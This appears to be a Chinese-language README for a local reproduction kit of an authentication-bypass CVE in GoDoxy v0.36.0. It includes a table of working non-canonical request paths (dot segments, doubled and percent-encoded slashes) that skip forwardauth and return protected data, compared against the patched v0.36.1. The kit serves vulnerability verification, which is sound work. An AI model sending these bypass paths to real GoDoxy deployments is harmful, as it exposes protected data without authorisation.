# GoDoxy 0.36.0 — CVE-2026-160570 复现（repro）

GoDoxy v0.36.0 中 `parseOnAtom()` 对中间件 `bypass` 的 `path` 谓词按**规范化路径**匹配，而反向代理向上游转发**原始路径拼写**。未认证攻击者发送非规范路径（点段、重复斜杠、percent-encoded 斜杠）即可让请求命中路径豁免、跳过认证中间件（forwardauth），并被上游（Flask/Werkzeug）路由到受保护的 catch-all 处理器，读取受保护数据。修复见 v0.36.1（commit `ef63bdb60a01424e7d510f094576467d70905457`）。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 复现报告：`REPORT-CVE-2026-160570.md`
- PoC：`poc/cve-2026-160570.py`
- 证据：`evidence/CVE-2026-160570.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展候选文档：`docs/CVE-2026-160570-nvd-candidates.md`

## 镜像与环境

- 镜像：`godoxy:0.36.0-w017`
  - digest：`sha256:9d3bfc34e0e3aad254e7e81ca3fa44fe1cb4d15e85678f09df10f8de9bafb425`
  - 体积：瘦身后 112,641,775 字节（基线 182,435,651 字节；profile `repro-rebuild`）
  - 外部 tar：`/home/wsl/chat/docker_tar/godoxy_0.36.0_w017.tar`（sha256 `dcc017099ead6a393a8c24a01be7acd2f28fd648e36858059ffa1477d9d6c349`，115,294,208 字节）
  - 命名说明：镜像 tag 采用无前缀的既有项目惯例并带唯一后缀 `-w017`（交付文本内不出现脱敏字面量）
- 镜像内组成（单容器多进程）：
  - `/app/run`：GoDoxy v0.36.0 官方静态二进制（取自 `ghcr.io/yusing/godoxy:v0.36.0`）
  - `/app/servers/upstream.py`：Flask 3.1.3 应用（`/public/<path>` 公开；`/`、`/<path:p>` catch-all 返回 `CONFIDENTIAL-ADMIN-DATA`，自身无认证，信赖 GoDoxy）
  - `/app/servers/auth.py`：ForwardAuth 后端（Cookie `session=valid-w017` → 200 + `Remote-User: alice`，否则 401）
  - `/app/config/config.yml`、`/app/config/apps.yml`：entrypoint `forwardauth`（route `tinyauth`，`/auth`）；路由 `app` 的豁免 `path glob("/public/*")`
  - 监听：GoDoxy HTTP `:8080`（容器内）、API `127.0.0.1:8888`；上游 `127.0.0.1:9000`；认证 `127.0.0.1:9001`
- 启动（宿主端口只绑 `127.0.0.1`；非 `--network host`、无特权、无 docker.sock）：

```bash
docker run -d --name godoxy-w017-repro -p 127.0.0.1:18217:8080 godoxy:0.36.0-w017
```

从 tar 恢复：`docker load -i /home/wsl/chat/docker_tar/godoxy_0.36.0_w017.tar`

## 复现（PoC）

```bash
# 解压/恢复镜像后起容器；PoC 的所有请求带 Host: app 与 X-Repro-Nonce
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-160570.py \
     --project . --target http://127.0.0.1:18217 --cve CVE-2026-160570 \
     --capture-port 18217 --update-manifest
# → REPRO_VERIFY: PASS
```

手工对照（均无 Cookie）：

| 请求（`--path-as-is`） | v0.36.0 | v0.36.1（对照） | 说明 |
|---|---|---|---|
| `GET /admin/secret` | 401 | 401 | 受保护路径，未认证被拒 |
| `GET /admin/secret` + 有效 Cookie | 200 `CONFIDENTIAL-ADMIN-DATA` | 200 | 认证正常、资源确实受保护 |
| `GET /public/y` | 200 `PUBLIC` | 200 `PUBLIC` | 设计上的公开豁免 |
| `GET /public/../admin/secret` | 401 | 401 | 穿越出豁免前缀被规范化挡住 |
| `GET /x/../public/y` | **200 `CONFIDENTIAL-ADMIN-DATA`** | 401 | 触发：规范化后 `/public/y` 命中豁免，Flask 按原始拼写路由到受保护 catch-all |
| `GET /public//y` | **200 `CONFIDENTIAL-ADMIN-DATA`** | 401 | 触发：重复斜杠 |
| `GET /public/%2fy` | **200 `CONFIDENTIAL-ADMIN-DATA`** | 401 | 触发：percent-encoded 斜杠 |

v0.36.1 对照镜像（不交付）：`godoxy:0.36.1-w017-control`，同镜像内容仅换 GoDoxy 二进制为官方 v0.36.1；同一 PoC 输出 `REPRO_VERDICT: FAIL`（3 个触发全部 401）。

## 边界（如实）

- “GoDoxy 与上游对路径解释不一致”是触发前提（公告 CVSS AC:H）：上游若先做 `path.Clean` 式归一（nginx、`posixpath.normpath` 等），触发路径会被归一到 `/public/y`（公开）而不泄露。本复现用真实 Flask/Werkzeug（按原始拼写路由）。
- 取反谓词（`!path` / `path !...`）、多 OR 分支、其他中间件（`oidc`、`cidr_whitelist`）、HTTPS/HTTP2/WebSocket 未动态覆盖。
- 对照镜像 `godoxy:0.36.1-w017-control` 与基线镜像 `godoxy:0.36.0-w017-naive` 仅用于瘦身/对照测量，不交付（见构建目录，清理时归档到 sibling `_build`）。
- 扩展检索（NVD+CVE.org，keyword=godoxy）：`NVD_SEARCH: OK found=4 selected=0`（3 条候选均 skipped：version-mismatch / no-cpe），未复现候选，详见 `docs/CVE-2026-160570-nvd-candidates.md`。

## 安全提示

容器仅供本机复现：端口必须绑定 `127.0.0.1`，认证后端使用固定测试 Cookie（`session=valid-w017`），API 口令为测试值；严禁暴露到公网或不可信网络。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160570 | PASS | 70 | evidence/CVE-2026-160570.pcap | poc/cve-2026-160570.py | REPORT-CVE-2026-160570.md | GoDoxy v0.36.0 无 Cookie 非规范路径 /x/../public/y,/public//y,/public/%2fy 全部 200 且回显受保护数据 (CONFIDENTIAL-ADMIN-DATA, nonce 回显) 跳过 forwardauth；对照组 /admin/secret 401、/public/../admin/secret 401、带会话 /admin/secret 200、/public/y 200 公开 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
